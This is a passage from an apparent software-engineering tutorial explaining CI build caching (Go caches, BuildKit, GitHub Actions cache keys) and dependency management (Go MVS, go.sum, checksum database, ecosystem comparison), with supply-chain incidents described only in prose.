  <text x="630" y="96" text-anchor="middle">code change: reruns</text><text x="630" y="113" text-anchor="middle" class="small">that package and its importers</text>
  <rect class="box bad" x="500" y="132" width="260" height="46" rx="8"/>
  <text x="630" y="152" text-anchor="middle">env var or testdata change: reruns</text><text x="630" y="169" text-anchor="middle" class="small">only the test that read it</text>
  <rect class="box muted" x="500" y="188" width="260" height="46" rx="8"/>
  <text x="630" y="208" text-anchor="middle">-count=1 or other flags: never cached</text><text x="630" y="225" text-anchor="middle" class="small">every package reruns</text>
</svg>
<figcaption>All four outcomes are real runs from the example below.</figcaption>
</figure>

<h3>Docker layers and remote caches</h3>
<p>BuildKit reuses a layer when its instruction and inputs match, and <code>RUN --mount=type=cache</code> keeps Go's caches between builds without baking them into the image (both covered on the <a href="#docker">Docker</a> page). A fresh CI runner has no local BuildKit cache, so you <strong>export</strong> it with <code>--cache-to</code> and <strong>import</strong> it with <code>--cache-from</code>. Backends include <code>inline</code> (inside the image), <code>registry</code> (a separate cache image), <code>local</code>, <code>gha</code> (the GitHub Actions cache) and experimental <code>s3</code>/<code>azblob</code>. <code>mode=min</code> (default) exports only the layers of the final image; <code>mode=max</code> also exports intermediate stages, such as the build stage of a multi-stage Dockerfile: more hits, more storage.</p>
<pre><code>docker buildx build -t ghcr.io/acme/greeter:3f9c2e1 --push &#92;
  --cache-from type=registry,ref=ghcr.io/acme/greeter:buildcache &#92;
  --cache-to   type=registry,ref=ghcr.io/acme/greeter:buildcache,mode=max .</code></pre>

<p><strong>Remote and distributed caches</strong> share results across every developer and CI machine, keyed by a hash of each task's inputs:</p>
<ul>
  <li><strong>Bazel</strong>: an action cache (action hash → result) plus a content-addressable store of output files, over HTTP or gRPC. Hits depend on actions being reproducible.</li>
  <li><strong>Gradle</strong>: the build cache keys each cacheable task's outputs by its inputs; local or remote (<code>HttpBuildCache</code>); off by default, enabled with <code>--build-cache</code> or <code>org.gradle.caching=true</code>.</li>
  <li><strong>Nx</strong>: hashes source files, config, dependency versions and flags per task; remote caching via Nx Cloud or self-hosted storage.</li>
  <li><strong>Turborepo</strong>: shares task outputs; Vercel offers a managed remote cache, and any server implementing its Remote Caching API can be self-hosted.</li>
</ul>

<h3>Cold vs warm</h3>
<figure class="diagram">
<svg viewBox="0 0 780 260" role="img" aria-label="Timeline of the greeter pipeline steps on a laptop. Cold caches: vet 3.9 s, test with race 7.6 s, build 3.6 s, total 15.1 s. Warm caches: total 0.2 s.">
  <text x="20" y="80" class="title">cold</text><text x="20" y="98" class="small">empty caches</text>
  <rect class="box bad" x="150" y="60" width="148" height="30" rx="4"/><text x="224" y="79" text-anchor="middle" class="small">vet 3.9 s</text>
  <rect class="box bad" x="298" y="60" width="289" height="30" rx="4"/><text x="443" y="79" text-anchor="middle" class="small">test -race 7.6 s</text>
  <rect class="box bad" x="587" y="60" width="137" height="30" rx="4"/><text x="655" y="79" text-anchor="middle" class="small">build 3.6 s</text>
  <rect class="box ok" x="150" y="150" width="4" height="30" rx="4"/><text x="160" y="169" class="small">vet 0.1 s, test (cached) 0.1 s, build 0.0 s: total 0.2 s</text>
  <text x="20" y="170" class="title">warm</text><text x="20" y="188" class="small">caches restored</text>
  <text x="723" y="52" text-anchor="end" class="small">total 15.1 s</text>
  <path class="line" d="M150 220 H740"/>
  <path class="line" d="M150 220 V226"/><text x="150" y="240" text-anchor="middle" class="small">0 s</text>
  <path class="line" d="M264 220 V226"/><text x="264" y="240" text-anchor="middle" class="small">3 s</text>
  <path class="line" d="M378 220 V226"/><text x="378" y="240" text-anchor="middle" class="small">6 s</text>
  <path class="line" d="M492 220 V226"/><text x="492" y="240" text-anchor="middle" class="small">9 s</text>
  <path class="line" d="M606 220 V226"/><text x="606" y="240" text-anchor="middle" class="small">12 s</text>
  <path class="line" d="M720 220 V226"/><text x="720" y="240" text-anchor="middle" class="small">15 s</text>
  <text x="20" y="20" class="small">Same commands as the CI job; real laptop timings from the CI/CD page. Restoring the cache costs time too: here it holds 113 MB.</text>
</svg>
<figcaption>Most of a cold Go pipeline is compiling the standard library and dependencies into an empty <code>GOCACHE</code>. With caches restored, only changed packages recompile and unchanged tests print (cached).</figcaption>
</figure>

<table>
  <tr><th>Cache</th><th>Typical key</th><th>Invalidated by</th><th>Typical win</th></tr>
  <tr><td><strong>Module / package downloads</strong> (<code>GOMODCACHE</code>, npm, pip)</td><td>OS + hash of the lockfile (<code>go.sum</code>)</td><td>Adding, removing or bumping a dependency</td><td>No network fetch; big for npm-sized trees, small for few deps</td></tr>
  <tr><td><strong>Compile outputs</strong> (<code>GOCACHE</code>)</td><td>OS + arch + lockfile hash (+ commit, restore by prefix); Go keys each package internally</td><td>Source, toolchain version, build flags, GOOS/GOARCH</td><td>Only changed packages recompile; often the biggest win</td></tr>
  <tr><td><strong>Test results</strong> (Go, Bazel, Nx, Turborepo)</td><td>Test binary + flags + files and env read</td><td>Code change in the package or its deps, testdata, env vars, uncacheable flags</td><td>Unchanged packages skip their tests entirely</td></tr>
  <tr><td><strong>Docker layers</strong> (BuildKit)</td><td>Instruction + its inputs + the layer below</td><td>Any change at or above a step invalidates every step after it</td><td>Skip base pulls and dependency steps</td></tr>
  <tr><td><strong>Remote build cache</strong> (Bazel, Gradle, Nx, Turborepo)</td><td>Hash of each task's declared inputs</td><td>Any declared input; undeclared inputs cause wrong hits</td><td>Reuse work done by any teammate or CI run</td></tr>
</table>

<h3>Hermetic and reproducible builds</h3>
<p>A cache can only be trusted if the same inputs really give the same output. A <strong>hermetic</strong> build uses only declared inputs: no reading the clock, the network, <code>$HOME</code> or whatever happens to be installed. A <strong>reproducible</strong> build produces bit-identical output from the same source. Go's toolchains have been perfectly reproducible since Go 1.21 (Russ Cox, "Perfectly Reproducible, Verified Go Toolchains", 2023). For your own binaries the same post recommends <code>-trimpath</code>, which removes the checkout directory from the binary, and <code>CGO_ENABLED=0</code> to keep the host C toolchain out of the inputs. The example shows <code>-trimpath</code> making two checkouts produce the same bytes.</p>

<h2>Example</h2>
<p>A small module, <code>example.com/shop</code>, with three packages and one dependency (<code>golang.org/x/text</code>): <code>price</code> formats amounts, <code>config</code> reads an env var, <code>catalog</code> loads a JSON file its test reads from <code>testdata/</code>. The config package:</p>
<pre><code>// Currency returns SHOP_CURRENCY, or EUR when it is unset.
func Currency() string {
	if c := os.Getenv("SHOP_CURRENCY"); c != "" {
		return c
	}
	return "EUR"
}</code></pre>
<p><strong>Cold, then warm.</strong> The script points <code>GOCACHE</code> and <code>GOMODCACHE</code> at new, empty directories (so it starts like a fresh CI runner and never touches the real caches), then runs each command twice. One laptop run, times rounded:</p>
<pre><code>$ go env GOCACHE GOMODCACHE
$TMPDIR/swe-cicd-a/gocache
$TMPDIR/swe-cicd-a/gomodcache

$ go mod download -x
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.mod
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.mod: 200 OK (0.180s)
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.info
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.info: 200 OK (0.059s)
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.zip
# get https://proxy.golang.org/golang.org/x/text/@v/v0.44.0.zip: 200 OK (0.057s)
real 1.1s

$ go build -o /dev/null .
real 1.9s

$ go build -o /dev/null .
real 0.1s

$ go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	0.105s
ok  	example.com/shop/config	0.102s
ok  	example.com/shop/price	0.103s
real 1.0s

$ go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	(cached)
ok  	example.com/shop/config	(cached)
ok  	example.com/shop/price	(cached)
real 0.0s</code></pre>
<p>The cold <code>go build</code> spends its 1.9 s compiling the standard library and <code>x/text</code>; the warm one takes 0.1 s. The second <code>go test</code> runs nothing at all.</p>
<p><strong>What invalidates the test cache.</strong> Four changes, one at a time, then <code>-count=1</code>:</p>
<pre><code># append a comment line to price/price.go
$ go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	(cached)
ok  	example.com/shop/config	(cached)
ok  	example.com/shop/price	(cached)
real 0.1s

# real change: add a negative-amount branch to Format in price/price.go
$ go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	(cached)
ok  	example.com/shop/config	(cached)
ok  	example.com/shop/price	0.102s
real 0.2s

# no file changes; only an environment variable the config test reads
$ SHOP_CURRENCY=USD go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	(cached)
ok  	example.com/shop/config	0.095s
ok  	example.com/shop/price	(cached)
real 0.2s

# add a product to catalog/testdata/products.json
$ go test ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	0.111s
ok  	example.com/shop/config	(cached)
ok  	example.com/shop/price	(cached)
real 0.2s

$ go test -count=1 ./...
?   	example.com/shop	[no test files]
ok  	example.com/shop/catalog	0.111s
ok  	example.com/shop/config	0.107s
ok  	example.com/shop/price	0.106s
real 0.2s

$ du -sh $TMPDIR/swe-cicd-a/gocache $TMPDIR/swe-cicd-a/gomodcache
 77M	$TMPDIR/swe-cicd-a/gocache
 36M	$TMPDIR/swe-cicd-a/gomodcache</code></pre>
<ul>
  <li>The <strong>comment</strong> stayed <code>(cached)</code>: the source changed, but the compiled test binary did not, and that is what the key uses.</li>
  <li>The <strong>code change</strong> reran only <code>price</code>. Packages that import it would rerun too; here nothing does except <code>main</code>, which has no tests.</li>
  <li><strong><code>SHOP_CURRENCY</code></strong> reran only <code>config</code>, the only test that called <code>os.Getenv</code>. The <strong>testdata</strong> edit reran only <code>catalog</code>.</li>
  <li><strong><code>-count=1</code></strong> reran everything. The two cache directories already hold 113 MB for this tiny module.</li>
</ul>
<p><strong>Reproducible output.</strong> The same source copied to two directories and built with and without <code>-trimpath</code> (first 16 hex digits of the SHA-256):</p>
<pre><code>$ go build  (same source copied to two directories)
743682de77921517  app-a
e096d3ef0569fa9e  app-b

$ go build -trimpath (same source copied to two directories)
b70257ad3ac23ed9  app-a
b70257ad3ac23ed9  app-b</code></pre>
<p>Without <code>-trimpath</code> the checkout path is embedded and the binaries differ; with it they are identical.</p>

<p><strong>The CI side.</strong> <code>actions/setup-go</code> caches Go modules and build outputs by default, keyed on a hash of <code>go.mod</code> in the repo root (point <code>cache-dependency-path</code> at <code>go.sum</code> or several files to change that), which is what the <a href="#ci-cd">CI/CD</a> example uses. When you need control, use <code>actions/cache</code> directly. This workflow (actionlint-clean, not run on GitHub) restores on every run but saves only on pushes to <code>main</code>:</p>
<pre><code>name: test

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-go@v7
        with:
          go-version-file: go.mod
          cache: false # we manage the cache ourselves below
      - id: paths
        run: |
          echo "gocache=$(go env GOCACHE)" &gt;&gt; "$GITHUB_OUTPUT"
          echo "gomodcache=$(go env GOMODCACHE)" &gt;&gt; "$GITHUB_OUTPUT"
      # Every run may restore: exact key first, then the newest prefix match.
      - uses: actions/cache/restore@v6
        with:
          path: |
            &#36;{{ steps.paths.outputs.gocache }}
            &#36;{{ steps.paths.outputs.gomodcache }}
          key: go-&#36;{{ runner.os }}-&#36;{{ runner.arch }}-&#36;{{ hashFiles('**/go.sum') }}-&#36;{{ github.sha }}
          restore-keys: |
            go-&#36;{{ runner.os }}-&#36;{{ runner.arch }}-&#36;{{ hashFiles('**/go.sum') }}-
            go-&#36;{{ runner.os }}-&#36;{{ runner.arch }}-
      - run: go test ./...
      # Only trusted pushes to main write the cache; PR code never does.
      - if: github.event_name == 'push'
        uses: actions/cache/save@v6
        with:
          path: |
            &#36;{{ steps.paths.outputs.gocache }}
            &#36;{{ steps.paths.outputs.gomodcache }}
          key: go-&#36;{{ runner.os }}-&#36;{{ runner.arch }}-&#36;{{ hashFiles('**/go.sum') }}-&#36;{{ github.sha }}</code></pre>
<p>How <code>actions/cache</code> matches: exact <code>key</code> first, then each <code>restore-keys</code> prefix in order, taking the newest entry; the current branch is searched before the default branch. An entry cannot be changed once saved, which is why the key ends with the commit SHA: each push to <code>main</code> saves a fresh entry and the prefix match picks it up. Caches made on a PR are scoped to that PR's merge ref. The default limit is 10 GB per repository, and entries unused for 7 days are evicted.</p>

<p><strong>Real-world scenario (hypothetical).</strong> A Go monorepo with 600 packages takes 14 minutes in CI from cold. Caching <code>GOMODCACHE</code> and <code>GOCACHE</code> brings a typical one-package change to 3 minutes, of which 40 s is restoring a 2 GB cache. Six months later the cache is 9 GB, takes 3 minutes to restore and hits rarely, because the key includes <code>go.sum</code> and dependencies change daily. They add a weekly cache reset, restore by an OS + arch prefix, and drop the <code>gha</code> Docker cache for images that rebuild in under a minute anyway.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Poisoned caches from untrusted code.</strong> If a workflow that runs untrusted input (a fork PR under <code>pull_request_target</code>, an issue-comment bot) can <em>write</em> a cache entry in the default-branch scope, a later release workflow restores attacker-controlled files. Adnan Khan's 2024 research ("The Monsters in Your Build Cache") showed this against real projects. Save caches only from trusted pushes; in June 2026 GitHub started issuing read-only cache tokens to untrusted triggers that run in the default-branch scope.</li>
  <li><strong>Keys too broad.</strong> A key that ignores an input (the OS, the Go version, a code generator) restores stale output. Go's own <code>GOCACHE</code> is safe here because Go checks every input itself, but a cached <code>node_modules</code> or <code>bin/</code> directory is not.</li>
  <li><strong>Keys too narrow.</strong> Keying on the commit SHA with no restore-keys misses on every run. Exact key specific, restore-keys general.</li>
  <li><strong>Caching across OS and arch.</strong> Compiled outputs and native modules from Linux x64 are useless or harmful on arm64 or macOS. Put <code>runner.os</code> and <code>runner.arch</code> in every key.</li>
  <li><strong>A cache bigger than the work it saves.</strong> Restoring and saving takes time and storage. Measure restore time against the cold step; drop caches that are slower than rebuilding, and prune ones that grow forever.</li>
  <li><strong><code>-count=1</code> everywhere.</strong> Often added to "fix" a test that depends on something Go cannot see (a database, the network, the clock). It throws away all test caching. Mark only those tests, or fix them to declare their inputs.</li>
  <li><strong>Undeclared inputs.</strong> A test that reads a file outside the module, or a Bazel/Nx task that reads an undeclared file, gets a cache hit when it should rerun. Make builds hermetic, then trust the cache.</li>
</ul>
<div class="callout warn"><strong>A cache is part of your supply chain.</strong> Whatever writes to it can change what your release builds contain. Treat cache write access like push access to <code>main</code>.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Cache pure functions of their inputs, keyed by a hash of those inputs: dependencies, compile outputs, layers, test results.</li>
  <li>For Go, keep <code>GOMODCACHE</code> and <code>GOCACHE</code> between runs: 15 s cold became 0.2 s warm here, and unchanged packages print (cached).</li>
  <li>Exact key specific (OS, arch, lockfile), restore-keys general; only trusted runs save.</li>
  <li>Hermetic, reproducible builds (<code>-trimpath</code>, no hidden inputs) are what make a cache safe to trust.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#ci-cd">CI/CD</a> · <a href="#docker">Docker</a> · <a href="#dependency-hell">Dependency Hell</a> · <a href="#real-world-release-pipeline">Real-World Release Pipeline</a> · <a href="#caching">Caching</a></p>
`;
CONTENT["dependency-hell"] = `
<p class="tldr"><strong>TL;DR</strong>: Your service depends on a few libraries, and they depend on dozens more. <strong>Dependency hell</strong> is what happens when those <em>transitive</em> dependencies disagree (A wants C v1.2, B wants C v1.4), break each other, or quietly ship bad code. It is like a shared kitchen: every cook brings their own ingredients, and someone has to decide which jar of salt the whole team uses. Each ecosystem picks differently; Go picks the <em>highest minimum</em> anyone asked for, records hashes in <code>go.sum</code>, and gives a new major version a new import path.</p>

<h2>The problem it solves</h2>
<p>You write <code>require</code> for five modules; <code>go list -m all</code> shows forty. Every one of them is code you ship, run and are responsible for. Three things go wrong:</p>
<ul>
  <li><strong>Conflicts.</strong> Two of your dependencies need different versions of the same third one (the <em>diamond</em>). Some tool must pick one version, or keep two copies, or give up.</li>
  <li><strong>Drift.</strong> A build that worked yesterday picks up a new release today and breaks, or two machines resolve different versions. Builds must be repeatable.</li>
  <li><strong>Supply chain.</strong> A dependency is unpublished, hijacked or backdoored. You need to notice that the bytes changed, and know whether a known vulnerability is in code you actually call.</li>
</ul>
<p><a href="#semantic-versioning">Semantic versioning</a> says what a version <em>promises</em>; dependency management resolves, pins, verifies and updates the graph.</p>

<h2>How it works</h2>
<p><strong>The diamond.</strong> Your app requires A and B. A was tested with C v1.2.0, B needs a function added in C v1.4.0. The resolver must answer: which C goes into the binary?</p>
<figure class="diagram">
<svg viewBox="0 0 780 400" role="img" aria-label="Diamond dependency: app requires A and B; A requires C v1.2.0 and B requires C v1.4.0. Go MVS picks one copy of C v1.4.0; npm can install two copies in nested node_modules; pip installs one version that must satisfy every range or fails.">
  <defs><marker id="arr-dep-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="330" y="16" width="120" height="34" rx="8"/><text x="390" y="38" text-anchor="middle" class="title">your app</text>
  <rect class="box" x="200" y="80" width="120" height="34" rx="8"/><text x="260" y="102" text-anchor="middle">lib A</text>
  <rect class="box" x="460" y="80" width="120" height="34" rx="8"/><text x="520" y="102" text-anchor="middle">lib B</text>
  <rect class="box accent" x="330" y="140" width="120" height="34" rx="8"/><text x="390" y="162" text-anchor="middle" class="title">lib C: which?</text>
  <path class="line" d="M370 50 L285 79" marker-end="url(#arr-dep-1)"/>
  <path class="line" d="M410 50 L495 79" marker-end="url(#arr-dep-1)"/>
  <path class="line" d="M280 114 L350 139" marker-end="url(#arr-dep-1)"/>
  <path class="line" d="M500 114 L430 139" marker-end="url(#arr-dep-1)"/>
  <text x="305" y="160" text-anchor="end" class="small">A requires C v1.2.0</text>
  <text x="475" y="160" class="small">B requires C v1.4.0</text>
  <text x="390" y="196" text-anchor="middle" class="small">three ecosystems, three answers</text>

  <rect class="box ok" x="20" y="210" width="236" height="176" rx="10"/>
  <text x="138" y="234" text-anchor="middle" class="title">Go: minimal version selection</text>
  <text x="138" y="256" text-anchor="middle" class="small">each require is a minimum (≥)</text>
  <text x="138" y="274" text-anchor="middle" class="small">pick the highest minimum: v1.4.0</text>
  <rect class="box" x="58" y="286" width="160" height="30" rx="6"/><text x="138" y="306" text-anchor="middle">C v1.4.0 (1 copy)</text>
  <text x="138" y="336" text-anchor="middle" class="small">A also runs on v1.4.0, which is OK</text>
  <text x="138" y="352" text-anchor="middle" class="small">because v1.x must stay compatible</text>
  <text x="138" y="372" text-anchor="middle" class="small">never "latest": no surprise upgrades</text>

  <rect class="box accent" x="272" y="210" width="236" height="176" rx="10"/>
  <text x="390" y="234" text-anchor="middle" class="title">npm: nested copies</text>
  <text x="390" y="256" text-anchor="middle" class="small">ranges like ^1.2.0 float to newest match</text>
  <text x="300" y="282" class="small">node_modules/</text>
  <text x="300" y="300" class="small">├ C@1.4.0   (hoisted, B uses it)</text>
  <text x="300" y="318" class="small">├ B@1.0.0</text>
  <text x="300" y="336" class="small">└ A/node_modules/C@1.2.0</text>
  <text x="390" y="356" text-anchor="middle" class="small">conflicts become duplicate copies;</text>
  <text x="390" y="372" text-anchor="middle" class="small">peer deps must share one: ERESOLVE</text>

  <rect class="box" x="524" y="210" width="236" height="176" rx="10"/>
  <text x="642" y="234" text-anchor="middle" class="title">pip: one version per env</text>
  <text x="642" y="256" text-anchor="middle" class="small">one site-packages, one C</text>
  <rect class="box ok" x="552" y="268" width="180" height="40" rx="6"/>
  <text x="642" y="285" text-anchor="middle" class="small">C&gt;=1.2 and C&gt;=1.4</text>
  <text x="642" y="300" text-anchor="middle" class="small">→ installs C 1.4.x</text>
  <rect class="box bad" x="552" y="318" width="180" height="40" rx="6"/>
  <text x="642" y="335" text-anchor="middle" class="small">C==1.2.0 and C&gt;=1.4</text>
  <text x="642" y="350" text-anchor="middle" class="small">→ ResolutionImpossible</text>
  <text x="642" y="376" text-anchor="middle" class="small">fix: loosen a pin, or a venv per app</text>
</svg>
<figcaption>Same diamond, three policies. Go never holds two copies of the same major version; npm may; pip cannot.</figcaption>
</figure>

<p><strong>Go's rules in one place.</strong></p>
<ul>
  <li><strong><code>go.mod</code></strong> lists <em>minimum</em> versions. <strong>Minimal version selection (MVS)</strong> walks the requirement graph and keeps, for each module, the highest version anyone requires. Not the newest published: the newest <em>required</em>. The result (the <em>build list</em>) is deterministic from the <code>go.mod</code> files alone, so Go needs no separate lockfile.</li>
  <li><strong><code>go.sum</code></strong> stores a SHA-256 (<code>h1:</code>) hash for each module zip and each <code>go.mod</code> file. A downloaded module whose hash doesn't match fails the build.</li>
  <li><strong><code>GOPROXY</code></strong> (default <code>https://proxy.golang.org,direct</code>) serves module zips. The proxy caches what it serves and does not accept requests to remove it, so an author deleting a tag does not break your build (the left-pad failure mode).</li>
  <li><strong>The checksum database</strong> <code>sum.golang.org</code> is a public, append-only (transparency) log of <code>go.sum</code> lines. The first time anyone fetches a version, its hash is recorded; everyone afterwards gets the same hash, so a proxy or origin cannot serve you different bytes than everyone else.</li>
  <li><strong><code>GOPRIVATE</code></strong> (e.g. <code>*.corp.example.com</code>) is the default for <code>GONOPROXY</code> and <code>GONOSUMDB</code>: matching modules are fetched directly from your VCS and never sent to the public checksum DB.</li>
  <li><strong>Semantic import versioning.</strong> v2+ of a module has a different path (<code>example.com/c/v2</code>). To Go it is a different module, so v1 and v2 can both be in one build, and a breaking release never sneaks into someone's diamond.</li>
</ul>

<figure class="diagram">
<svg viewBox="0 24 780 276" role="img" aria-label="Go download and verify flow: go build asks GOPROXY for the module zip, hashes it, checks go.sum; if the line is missing it asks sum.golang.org and appends to go.sum; mismatch stops the build. GOPRIVATE modules go directly to the VCS and skip the checksum database.">
  <defs><marker id="arr-dep-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="20" y="40" width="130" height="50" rx="8"/>
  <text x="85" y="61" text-anchor="middle" class="title">go build</text>
  <text x="85" y="78" text-anchor="middle" class="small">needs x/text v0.3.7</text>
  <path class="line" d="M150 65 H188" marker-end="url(#arr-dep-2)"/>
  <rect class="box accent" x="190" y="40" width="160" height="50" rx="8"/>
  <text x="270" y="61" text-anchor="middle" class="title">GOPROXY</text>
  <text x="270" y="78" text-anchor="middle" class="small">proxy.golang.org (cache)</text>
  <path class="line" d="M350 65 H388" marker-end="url(#arr-dep-2)"/>
  <rect class="box" x="390" y="40" width="150" height="50" rx="8"/>
  <text x="465" y="61" text-anchor="middle">zip + go.mod</text>
  <text x="465" y="78" text-anchor="middle" class="small">hash → h1:olpwvP2K…</text>
  <path class="line" d="M540 65 H578" marker-end="url(#arr-dep-2)"/>
  <rect class="box" x="580" y="40" width="180" height="50" rx="8"/>
  <text x="670" y="61" text-anchor="middle" class="title">line in go.sum?</text>
  <text x="670" y="78" text-anchor="middle" class="small">compare hashes</text>

  <path class="line" d="M720 90 V138" marker-end="url(#arr-dep-2)"/>
  <text x="728" y="118" class="small">yes</text>
  <rect class="box ok" x="620" y="140" width="140" height="44" rx="8"/>
  <text x="690" y="158" text-anchor="middle" class="small">match → build</text>
  <text x="690" y="174" text-anchor="middle" class="small">mismatch → STOP</text>

  <path class="line" d="M620 90 L520 138" marker-end="url(#arr-dep-2)"/>
  <text x="555" y="114" text-anchor="end" class="small">no (first use)</text>
  <rect class="box" x="330" y="140" width="240" height="44" rx="8"/>
  <text x="450" y="158" text-anchor="middle">ask sum.golang.org</text>
  <text x="450" y="174" text-anchor="middle" class="small">append-only log, same answer for all</text>
  <path class="line" d="M330 162 H262" marker-end="url(#arr-dep-2)"/>
  <rect class="box ok" x="80" y="140" width="180" height="44" rx="8"/>
  <text x="170" y="158" text-anchor="middle" class="small">verified → append to</text>
  <text x="170" y="174" text-anchor="middle" class="small">go.sum, commit it</text>

  <path class="line dashed" d="M20 210 H760"/>
  <rect class="box muted" x="20" y="228" width="200" height="50" rx="8"/>
  <text x="120" y="249" text-anchor="middle" class="title">GOPRIVATE match</text>
  <text x="120" y="266" text-anchor="middle" class="small">git.corp.example.com/…</text>
  <path class="line" d="M220 253 H298" marker-end="url(#arr-dep-2)"/>
  <rect class="box muted" x="300" y="228" width="200" height="50" rx="8"/>
  <text x="400" y="249" text-anchor="middle">direct from your VCS</text>
  <text x="400" y="266" text-anchor="middle" class="small">no public proxy, no sum DB</text>
  <text x="520" y="249" class="small">go.sum still pins the hash after</text>
  <text x="520" y="266" class="small">the first download</text>
</svg>
<figcaption>go.sum makes every later build byte-identical; the checksum DB makes the <em>first</em> download match what everyone else got.</figcaption>
</figure>

<p><strong>Your escape hatches</strong>, all in the <em>main</em> module's <code>go.mod</code> (they are ignored in dependencies):</p>
<ul>
  <li><code>replace old =&gt; new</code>: use a fork or a local directory. Meant for development and urgent patches.</li>
  <li><code>exclude mod v1.3.0</code>: never use that version.</li>
  <li><code>retract v1.3.0 // bug</code>: the opposite direction. The <em>author</em> marks their own bad release; <code>@latest</code> and upgrades skip it, existing users keep building and see a warning.</li>
  <li><code>go mod vendor</code>: copy every needed package into <code>vendor/</code> and build from it (the default when <code>vendor/</code> exists and <code>go.mod</code> says go 1.14+). Useful for air-gapped builds and reviews; costs repo size.</li>
  <li><code>go mod tidy</code> adds what imports need and removes what they don't; <code>go mod graph</code> shows edges; <code>go mod why</code> answers "who pulled this in?".</li>
</ul>

<h3>Supply-chain incidents worth knowing</h3>
<figure class="diagram">
<svg viewBox="0 0 780 220" role="img" aria-label="Timeline: left-pad unpublished March 2016; event-stream compromised via flatmap-stream, found November 2018; xz utils backdoor CVE-2024-3094 found March 2024.">
  <path class="line" d="M40 44 H740"/>
  <path class="line" d="M135 38 V50"/><text x="135" y="28" text-anchor="middle" class="title">Mar 2016</text>
  <path class="line" d="M390 38 V50"/><text x="390" y="28" text-anchor="middle" class="title">Nov 2018</text>
  <path class="line" d="M645 38 V50"/><text x="645" y="28" text-anchor="middle" class="title">Mar 2024</text>
  <rect class="box bad" x="20" y="62" width="230" height="146" rx="8"/>
  <text x="135" y="84" text-anchor="middle" class="title">left-pad (npm)</text>
  <text x="135" y="106" text-anchor="middle" class="small">author unpublished 273 packages;</text>
  <text x="135" y="122" text-anchor="middle" class="small">a tiny one broke builds for</text>
  <text x="135" y="138" text-anchor="middle" class="small">~2.5 h; npm restored it and made</text>
  <text x="135" y="154" text-anchor="middle" class="small">unpublishing harder</text>
  <text x="135" y="186" text-anchor="middle" class="small">lesson: cache/mirror what you use</text>
  <rect class="box bad" x="275" y="62" width="230" height="146" rx="8"/>
  <text x="390" y="84" text-anchor="middle" class="title">event-stream (npm)</text>
  <text x="390" y="106" text-anchor="middle" class="small">a new maintainer added the dep</text>
  <text x="390" y="122" text-anchor="middle" class="small">flatmap-stream; a later version</text>
  <text x="390" y="138" text-anchor="middle" class="small">carried code that targeted the</text>
  <text x="390" y="154" text-anchor="middle" class="small">Copay bitcoin wallet</text>
  <text x="390" y="186" text-anchor="middle" class="small">lesson: who maintains it matters</text>
  <rect class="box bad" x="530" y="62" width="230" height="146" rx="8"/>
  <text x="645" y="84" text-anchor="middle" class="title">xz utils, CVE-2024-3094</text>
  <text x="645" y="106" text-anchor="middle" class="small">backdoor in release tarballs of</text>
  <text x="645" y="122" text-anchor="middle" class="small">5.6.0 and 5.6.1, aimed at sshd via</text>
  <text x="645" y="138" text-anchor="middle" class="small">liblzma; found because ssh logins</text>
  <text x="645" y="154" text-anchor="middle" class="small">got slower (~0.3 s → ~0.8 s)</text>
  <text x="645" y="186" text-anchor="middle" class="small">lesson: build from verified source</text>
</svg>
<figcaption>Three different failures: a package vanishing, a hijacked package, and a backdoor hidden in a widely used compression library's releases.</figcaption>
</figure>
<p>left-pad was unpublished on 22 March 2016 and republished by npm the same afternoon (npm's post-mortem). event-stream 3.3.6 added flatmap-stream in September 2018; the malicious payload was reported on 20 November 2018 and npm removed it (npm and Snyk write-ups). The xz backdoor was reported by Andres Freund on oss-security on 29 March 2024, before most distributions had shipped those versions. Go's proxy plus checksum DB answers the first case (bytes can't vanish or change); nothing automatic answers the other two: a correctly signed, correctly hashed release can still be malicious.</p>

<h3>Ecosystems compared</h3>
<table>
  <tr><th>Ecosystem</th><th>Resolution</th><th>Lock / pin file</th><th>On a version conflict</th></tr>
  <tr><td><strong>Go modules</strong></td><td>MVS: highest of the required minimums</td><td><code>go.mod</code> (+ <code>go.sum</code> hashes); no lockfile needed</td><td>Can't conflict within a major version: picks the higher one. Different majors = different paths, both kept.</td></tr>
  <tr><td><strong>npm</strong></td><td>Newest version matching each range (<code>^</code>, <code>~</code>)</td><td><code>package-lock.json</code></td><td>Installs nested duplicate copies. Peer dependencies must be shared; since npm 7 a mismatch fails with <code>ERESOLVE</code>.</td></tr>
  <tr><td><strong>pip</strong></td><td>Backtracking resolver (since 20.3) finds one version per package</td><td>None built in; <code>requirements.txt</code> with <code>==</code>, or pip-tools / Poetry / uv locks</td><td>One version per environment; impossible ranges fail with <code>ResolutionImpossible</code>.</td></tr>
  <tr><td><strong>Cargo (Rust)</strong></td><td>Newest compatible; semver-compatible ranges unified</td><td><code>Cargo.lock</code></td><td>Different semver-incompatible versions (1.x and 2.x) can coexist; same-major requests share one.</td></tr>
  <tr><td><strong>Maven / Gradle</strong></td><td>Maven: nearest declaration wins. Gradle: highest version wins</td><td>Optional (Gradle lockfiles, Maven <code>dependencyManagement</code>)</td><td>One version on the classpath; a lost conflict shows up at runtime as <code>NoSuchMethodError</code>.</td></tr>
</table>

<h2>Example</h2>
